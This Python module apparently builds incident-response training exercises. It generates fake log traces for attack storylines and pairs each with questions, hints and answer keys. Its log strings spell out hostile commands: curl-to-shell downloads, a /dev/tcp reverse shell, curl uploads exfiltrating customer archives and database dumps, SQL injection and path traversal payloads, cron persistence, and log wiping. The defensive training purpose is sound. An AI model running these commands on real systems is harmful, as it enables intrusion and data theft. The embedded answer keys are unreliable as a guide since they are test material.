"""The cases. Each function adds one storyline to a World and returns its briefing, steps and questions.

Only the traces of an attack are written (log lines); nothing here attacks anything.
"""
from .world import SCANNER_IP

SCENARIOS = {}


def scenario(sid, title, difficulty):
    def wrap(fn):
        SCENARIOS[sid] = {"id": sid, "title": title, "difficulty": difficulty, "build": fn}
        return fn
    return wrap


def step(sid, title, technique, points=10):
    return {"id": sid, "title": title, "technique": technique, "points": points}


def q(qid, text, kind, answer, points, hint, why):
    return {"id": qid, "text": text, "kind": kind, "answer": answer, "points": points, "hint": hint, "why": why}


def compromised(answer, why):
    return q("verdict", "Was there a compromise on this day? (yes / no)", "choice", "yes" if answer else "no", 10,
             "Decide last. A lot of noise is not the same as a successful attack.", why)


def hhmm(ts):
    return ts.strftime("%H:%M")


@scenario("guessed-password", "The guessed password", 1)
def guessed_password(w):
    r = w.rng
    ip, stage, victim = w.outside[0], w.outside[1], "deploy"
    t0 = t = w.at(r.randint(0, 5), r.randrange(50))
    for i in range(r.randint(14, 26)):
        t = w.later(t, 2, 6)
        name = r.choice(["root", "admin", "test", victim, victim, "oracle"])
        w.ssh_fail(t, name, ip, step="guess", invalid=name in ("admin", "test", "oracle"))
    for _ in range(6):
        t = w.later(t, 2, 5)
        w.ssh_fail(t, victim, ip, step="guess")
    login = t = w.later(t, 20, 60)
    w.ssh_ok(t, victim, ip, "password", step="login")
    t = w.later(t, 30, 90)
    w.sudo(t, victim, "/bin/bash", step="root")
    newuser = r.choice(["sysupd", "svcmon", "dbsync", "netadm"])
    t = w.later(t, 20, 60)
    w.proc(t, "root", "/usr/bin/bash", "bash -c \"curl -fsSL http://%s/i.sh | sh\"" % stage, step="stage")
    t = w.later(t, 10, 40)
    w.auth(t, "useradd", "new user: name=%s, UID=1099, GID=1099, home=/home/%s, shell=/bin/bash, from=/dev/pts/1" % (newuser, newuser), step="persist")
    t = w.later(t, 3, 8)
    w.auth(t, "usermod", "add '%s' to group 'sudo'" % newuser, step="persist")
    return {
        "briefing": "The on-call phone rang at breakfast: the CPU of web01 has been high since the night. Nobody deployed anything. "
                    "Find out whether somebody got in, how, and what they left behind.",
        "steps": [step("guess", "Passwords guessed over SSH", "T1110.001"), step("login", "Login with the guessed password", "T1078", 20),
                  step("root", "Root shell through sudo", "T1548.003"), step("stage", "Script downloaded and run", "T1059.004", 15),
                  step("persist", "New administrator account", "T1136.001", 20)],
        "questions": [
            q("ip", "Which address guessed the passwords?", "ip", ip, 10, "Count failed logins per source address in auth.log.", "It produced the long run of failures before the first success."),
            q("user", "Which account did the attacker log in with?", "text", victim, 10, "Look for an Accepted line from the same address.", "Accepted password for %s from %s." % (victim, ip)),
            q("login", "At what time (HH:MM) did the attacker log in?", "time", hhmm(login), 15, "The first success after the failures.", "The accepted login came at %s." % hhmm(login)),
            q("stage", "From which address was a script downloaded?", "ip", stage, 15, "Look in process.jsonl for curl after the login.", "curl piped a script from %s into a shell." % stage),
            q("newuser", "Which account was created to come back later?", "text", newuser, 15, "useradd writes to auth.log.", "%s was created and put into the sudo group." % newuser),
            compromised(True, "The guessed password worked and led to root.")],
    }


@scenario("slow-spray", "Low and slow", 2)
def slow_spray(w):
    r = w.rng
    ips = w.outside[:4]
    victim = r.choice(w.people[2:])
    targets = list(w.people) + ["deploy", "backup"]
    t = w.at(8, r.randrange(30))
    n = 0
    for rnd in range(5):
        r.shuffle(targets)
        for name in targets:
            t = w.later(t, 180, 330)
            if rnd == 4 and name == victim:
                break
            w.ssh_fail(t, name, ips[n % 4], step="spray")
            n += 1
        else:
            continue
        break
    login = t = w.later(t, 60, 200)
    winner = ips[n % 4]
    w.ssh_ok(t, victim, winner, "password", step="login")
    t = w.later(t, 60, 180)
    w.proc(t, victim, "/usr/bin/cat", "cat /etc/passwd", step="look")
    t = w.later(t, 20, 60)
    w.proc(t, victim, "/usr/bin/find", "find / -name id_rsa -o -name .pgpass -o -name credentials", step="look")
    t = w.later(t, 30, 80)
    keyfile = "/home/%s/.ssh/authorized_keys" % victim
    w.proc(t, victim, "/usr/bin/bash", "bash -c \"echo ssh-ed25519 AAAAC3NzExampleKeyOnly x >> %s\"" % keyfile, step="key")
    return {
        "briefing": "A colleague says their password manager warned about a reused password. No alarm fired. "
                    "Check whether anybody tried passwords across the company without tripping the brute-force rule.",
        "steps": [step("spray", "One password tried on many accounts", "T1110.003", 20), step("login", "Login to a sprayed account", "T1078", 20),
                  step("look", "Search for accounts and keys", "T1083"), step("key", "SSH key planted", "T1098.004", 20)],
        "questions": [
            q("count", "How many different addresses took part in the spraying?", "number", str(len(ips)), 15, "Group failed logins by address, but ignore people who then log in from their usual address.", "Four addresses took turns."),
            q("user", "Whose account was taken over?", "text", victim, 15, "An Accepted password line from an address that person never uses.", "%s logged in from %s, not from %s." % (victim, winner, w.home[victim])),
            q("ip", "From which address was the account taken over?", "ip", winner, 10, "Compare with the person's other logins.", "The successful login came from %s." % winner),
            q("login", "At what time (HH:MM)?", "time", hhmm(login), 10, "It follows the last failed attempt.", "At %s." % hhmm(login)),
            q("file", "Which file was changed to keep access?", "text", keyfile, 20, "process.jsonl, after the login.", "A public key was appended to %s." % keyfile),
            compromised(True, "One sprayed password was right.")],
    }


@scenario("webshell", "Something in the uploads", 2)
def webshell(w):
    r = w.rng
    ip = w.outside[0]
    t = w.at(r.randint(11, 18), r.randrange(40))
    for path in ("/.env", "/.git/config", "/phpinfo.php", "/backup.zip", "/admin/", "/config.php.bak"):
        t = w.later(t, 1, 3)
        w.web(t, ip, path, 404, 153, agent="Mozilla/5.0 zgrab/0.x", step="probe")
    t = w.later(t, 30, 90)
    w.web(t, ip, "/download?file=..%2f..%2f..%2f..%2fetc%2fpasswd", 400, 0, agent="curl/8.5.0", step="traverse")
    name = "/uploads/%s.php" % r.choice(["img_4471", "avatar", "invoice", "logo_new"])
    upload = t = w.later(t, 60, 180)
    w.web(t, ip, "/profile/avatar", 302, 0, method="POST", agent="curl/8.5.0", step="upload")
    first = None
    cmds = [("id", "id"), ("uname%20-a", "uname -a"), ("cat%20/etc/passwd", "cat /etc/passwd"), ("ls%20-la%20/var/www", "ls -la /var/www")]
    for enc, cmd in cmds:
        t = w.later(t, 8, 30)
        first = first or t
        w.web(t, ip, "%s?cmd=%s" % (name, enc), 200, r.randint(40, 900), agent="curl/8.5.0", step="shell")
        w.proc(t, "www-data", "/usr/bin/sh", "sh -c \"%s\"" % cmd, parent="/usr/sbin/php-fpm8.2", step="exec")
    back = w.outside[1]
    t = w.later(t, 20, 60)
    w.proc(t, "www-data", "/usr/bin/bash", "bash -c \"bash -i >& /dev/tcp/%s/4444 0>&1\"" % back, parent="/usr/sbin/php-fpm8.2", step="reverse")
    return {
        "briefing": "Marketing complains that a picture on the website does not open. The web server runs PHP and lets customers upload avatars. "
                    "Work out what was uploaded and what it was used for. The address %s is the company's own vulnerability scanner." % SCANNER_IP,
        "steps": [step("probe", "Probing for sensitive files", "T1595.002"), step("traverse", "Path traversal attempt", "T1190"),
                  step("upload", "File uploaded", "T1505.003", 10), step("shell", "Commands sent to the web shell", "T1505.003", 20),
                  step("exec", "The web server starts shells", "T1059.004", 20), step("reverse", "Reverse shell", "T1059.004", 20)],
        "questions": [
            q("ip", "Which address attacked the website?", "ip", ip, 10, "Not every 404 is an attack; see what follows the probing.", "It probed, uploaded a file and used it."),
            q("shell", "What is the path of the web shell?", "text", name, 20, "Look for a .php file under /uploads that takes parameters.", "%s was called with ?cmd=." % name),
            q("first", "At what time (HH:MM) was the first command run through it?", "time", hhmm(first), 10, "The first request with cmd= that returned 200.", "At %s." % hhmm(first)),
            q("account", "As which system user did the commands run?", "text", "www-data", 10, "process.jsonl shows the parent process.", "PHP-FPM runs as www-data."),
            q("back", "To which address did the reverse shell connect?", "ip", back, 20, "Look for /dev/tcp.", "bash connected to %s on port 4444." % back),
            q("upload", "At what time (HH:MM) was the file uploaded?", "time", hhmm(upload), 10, "A POST from the same address, shortly before.", "The POST to /profile/avatar at %s." % hhmm(upload)),
            compromised(True, "Commands ran on the server.")],
    }


@scenario("insider", "The last week at work", 3)
def insider(w):
    r = w.rng
    who = w.dev
    ip = w.home[who]
    t = login = w.at(r.randint(21, 22), r.randrange(50))
    w.ssh_ok(t, who, ip, step="login", host="db01")
    t = w.later(t, 60, 200)
    w.sudo(t, who, "/usr/bin/cat /etc/shadow", host="db01", step="shadow")
    w.proc(t, "root", "/usr/bin/cat", "cat /etc/shadow", host="db01", step="shadow")
    archive = "/tmp/%s.tar.gz" % r.choice(["photos", "notes", "old-mail"])
    t = w.later(t, 60, 180)
    w.proc(t, who, "/usr/bin/tar", "tar czf %s /srv/db/customers" % archive, host="db01", step="collect")
    dest = r.choice(["share.example.net", "drop.example.org", "files.example.net"])
    t = w.later(t, 30, 120)
    w.proc(t, who, "/usr/bin/curl", "curl -s -T %s https://%s/up/" % (archive, dest), host="db01", step="exfil")
    t = w.later(t, 20, 60)
    w.proc(t, who, "/usr/bin/rm", "rm -f %s" % archive, host="db01", step="clean")
    t = w.later(t, 5, 20)
    w.proc(t, who, "/usr/bin/bash", "bash -c \"history -c\"", host="db01", step="clean")
    return {
        "briefing": "HR asks quietly: a person with legitimate access is leaving on Friday, and customer data has shown up where it should not be. "
                    "There is no malware and no stranger in the logs. Note that a nightly job by the account backup archives /srv/db/dump: that one is fine.",
        "steps": [step("login", "Login outside office hours", "T1078", 5), step("shadow", "Password hashes read", "T1003.008", 20),
                  step("collect", "Customer data packed", "T1560.001", 20), step("exfil", "Archive uploaded", "T1048", 25),
                  step("clean", "Traces removed", "T1070.003", 15)],
        "questions": [
            q("user", "Which person is it?", "text", who, 15, "Who worked on db01 late in the evening?", "%s logged in at %s." % (who, hhmm(login))),
            q("data", "Which directory was packed?", "text", "/srv/db/customers", 15, "Look for tar, but not the one run by backup.", "/srv/db/customers went into %s." % archive),
            q("dest", "To which host was it uploaded?", "text", dest, 20, "curl -T uploads a file.", "It was sent to %s." % dest),
            q("hash", "Which sensitive system file was read through sudo?", "text", "/etc/shadow", 15, "sudo lines of the same person.", "/etc/shadow holds the password hashes."),
            q("login", "At what time (HH:MM) did the session start?", "time", hhmm(login), 10, "Their last login on db01.", "At %s." % hhmm(login)),
            compromised(True, "Data was taken by somebody with valid access. No break-in was needed.")],
    }


@scenario("update-trap", "A helpful install script", 3)
def update_trap(w):
    r = w.rng
    who = w.admin
    site = w.outside[0]
    t = w.at(r.randint(9, 15), r.randrange(50))
    run = t
    w.proc(t, who, "/usr/bin/bash", "bash -c \"curl -fsSL http://%s/setup.sh | sudo bash\"" % site, step="run")
    t = w.later(t, 2, 6)
    tool = "/tmp/.%s" % r.choice(["x11d", "cache", "dbusd"])
    w.proc(t, "root", "/usr/bin/curl", "curl -s -o %s http://%s/a" % (tool, site), step="drop")
    t = w.later(t, 2, 5)
    w.proc(t, "root", "/usr/bin/chmod", "chmod 755 %s" % tool, step="drop")
    t = w.later(t, 2, 5)
    w.proc(t, "root", tool, "%s -q" % tool, step="implant")
    cron = "/etc/cron.d/%s" % r.choice(["logrotated", "sysstat2", "fstrim2"])
    t = w.later(t, 5, 15)
    w.proc(t, "root", "/usr/bin/bash", "bash -c \"echo '*/10 * * * * root %s -q' > %s\"" % (tool, cron), step="cron")
    t = w.later(t, 5, 15)
    w.proc(t, "root", "/usr/sbin/ufw", "ufw disable", step="firewall")
    for _ in range(r.randint(5, 9)):
        t = w.later(t, 595, 605)
        w.proc(t, "root", tool, "%s -q" % tool, step="implant")
    return {
        "briefing": "An administrator followed a blog post to install a monitoring tool. Since then web01 makes an outgoing connection every ten minutes.",
        "steps": [step("run", "Install script piped into a root shell", "T1204.002", 20), step("drop", "Hidden file placed in /tmp", "T1105", 10),
                  step("implant", "Program runs from /tmp", "T1036.005", 20), step("cron", "Cron persistence", "T1053.003", 20),
                  step("firewall", "Firewall switched off", "T1562.004", 15)],
        "questions": [
            q("user", "Who ran the install script?", "text", who, 10, "Look for curl piped into bash.", "%s ran it with sudo." % who),
            q("ip", "From which address was it downloaded?", "ip", site, 10, "It is in the same command.", "http://%s/setup.sh" % site),
            q("tool", "What is the full path of the hidden program?", "text", tool, 20, "Files starting with a dot.", "%s was made executable and started." % tool),
            q("cron", "Which file makes it start again every ten minutes?", "text", cron, 20, "Something was written under /etc.", "%s runs it every ten minutes." % cron),
            q("off", "Which protection was switched off? (one word)", "text", "ufw", 10, "It is the firewall front end of Ubuntu.", "ufw disable"),
            q("time", "At what time (HH:MM) did it start?", "time", hhmm(run), 10, "The moment the script was run.", "At %s." % hhmm(run)),
            compromised(True, "The script installed a program that keeps running.")],
    }


@scenario("full-chain", "From the website to the database", 4)
def full_chain(w):
    r = w.rng
    ip, dest = w.outside[0], w.outside[1]
    t = w.at(r.randint(1, 4), r.randrange(50))
    for p in ("id=1%27%20OR%20%271%27=%271", "id=1%20UNION%20SELECT%20null,version()--", "id=1%20UNION%20SELECT%20login,hash%20FROM%20users--"):
        t = w.later(t, 5, 20)
        w.web(t, ip, "/products?%s" % p, 200, r.randint(900, 9000), agent="sqlmap/1.8 (https://sqlmap.org)", step="sqli")
    t = w.later(t, 300, 900)
    victim = w.dev
    login = t
    w.ssh_ok(t, victim, ip, "password", step="login")
    t = w.later(t, 60, 200)
    w.proc(t, victim, "/usr/bin/cat", "cat /home/%s/.ssh/id_rsa" % victim, step="creds")
    t = w.later(t, 30, 90)
    lateral = t
    w.ssh_ok(t, victim, "10.0.0.11", host="db01", step="lateral")
    t = w.later(t, 30, 90)
    w.sudo(t, victim, "/bin/bash", host="db01", step="root")
    t = w.later(t, 30, 90)
    w.proc(t, "root", "/usr/bin/pg_dump", "pg_dump -f /var/tmp/c.sql customers", host="db01", step="collect")
    t = w.later(t, 30, 120)
    w.proc(t, "root", "/usr/bin/curl", "curl -s -F f=@/var/tmp/c.sql http://%s/in" % dest, host="db01", step="exfil")
    t = w.later(t, 20, 60)
    w.proc(t, "root", "/usr/bin/truncate", "truncate -s 0 /var/log/auth.log", host="db01", step="wipe")
    return {
        "briefing": "A customer found their address in a public dump. The company has a web server (web01, 10.0.0.11) and a database server (db01). "
                    "Reconstruct the whole path.",
        "steps": [step("sqli", "SQL injection", "T1190", 15), step("login", "Login with a stolen password", "T1078", 10),
                  step("creds", "Private key read", "T1552.004", 15), step("lateral", "Move to db01", "T1021.004", 10),
                  step("root", "Root shell through sudo", "T1548.003", 10), step("collect", "Database dumped", "T1005", 15),
                  step("exfil", "Dump uploaded", "T1048", 15), step("wipe", "Log emptied", "T1070.002", 10)],
        "questions": [
            q("page", "Which page was vulnerable to SQL injection? (path without parameters)", "text", "/products", 10, "UNION SELECT in access.log.", "/products passed id= to the database."),
            q("ip", "Which address did it?", "ip", ip, 10, "The same request.", ip),
            q("user", "Whose account was used afterwards?", "text", victim, 10, "The same address logs in over SSH.", "%s logged in from %s." % (victim, ip)),
            q("login", "At what time (HH:MM) was the first SSH login by the attacker?", "time", hhmm(login), 10, "Search auth.log for the address.", "At %s." % hhmm(login)),
            q("lateral", "At what time (HH:MM) did they reach db01?", "time", hhmm(lateral), 15, "A login on db01 coming from web01.", "From 10.0.0.11 at %s." % hhmm(lateral)),
            q("db", "Which database was dumped?", "text", "customers", 10, "pg_dump", "customers"),
            q("dest", "To which address was it sent?", "ip", dest, 15, "curl -F", "It was posted to %s." % dest),
            compromised(True, "Web server, database server and customer data.")],
    }


@scenario("quiet-night", "Too many alarms", 2)
def quiet_night(w):
    r = w.rng
    ip = w.outside[0]
    t = w.at(r.randint(1, 5), r.randrange(50))
    n = r.randint(18, 30)
    for i in range(n):                                   # guessing that never succeeds: an attempt, not a compromise
        t = w.later(t, 2, 8)
        w.ssh_fail(t, r.choice(["root", "admin", "ubuntu", "pi"]), ip, invalid=True, step="noise-guess")
    who = w.admin
    t = w.at(r.randint(22, 23), r.randrange(50))
    w.ssh_ok(t, who, w.home[who])
    t = w.later(t, 30, 90)
    w.sudo(t, who, "/usr/bin/apt upgrade")
    t = w.later(t, 60, 200)
    w.sudo(t, who, "/usr/sbin/reboot")
    return {
        "briefing": "The new alarm rule fired all night and the manager wants to call the police. An administrator (%s) had announced "
                    "maintenance for late evening. The address %s is the company's own vulnerability scanner. Was anything broken into?" % (who, SCANNER_IP),
        "steps": [step("noise-guess", "Password guessing that failed", "T1110.001")],
        "questions": [
            q("ip", "Which outside address guessed passwords?", "ip", ip, 15, "Count Invalid user lines per address.", "%s tried %d names." % (ip, n)),
            q("success", "How many of its attempts succeeded?", "number", "0", 20, "Search for Accepted from that address.", "None."),
            q("admin", "Who did the late-evening maintenance?", "text", who, 15, "sudo lines after 22:00.", "%s, as announced, from the usual address." % who),
            compromised(False, "Attempts are not a compromise. The right report is short and calm.")],
    }
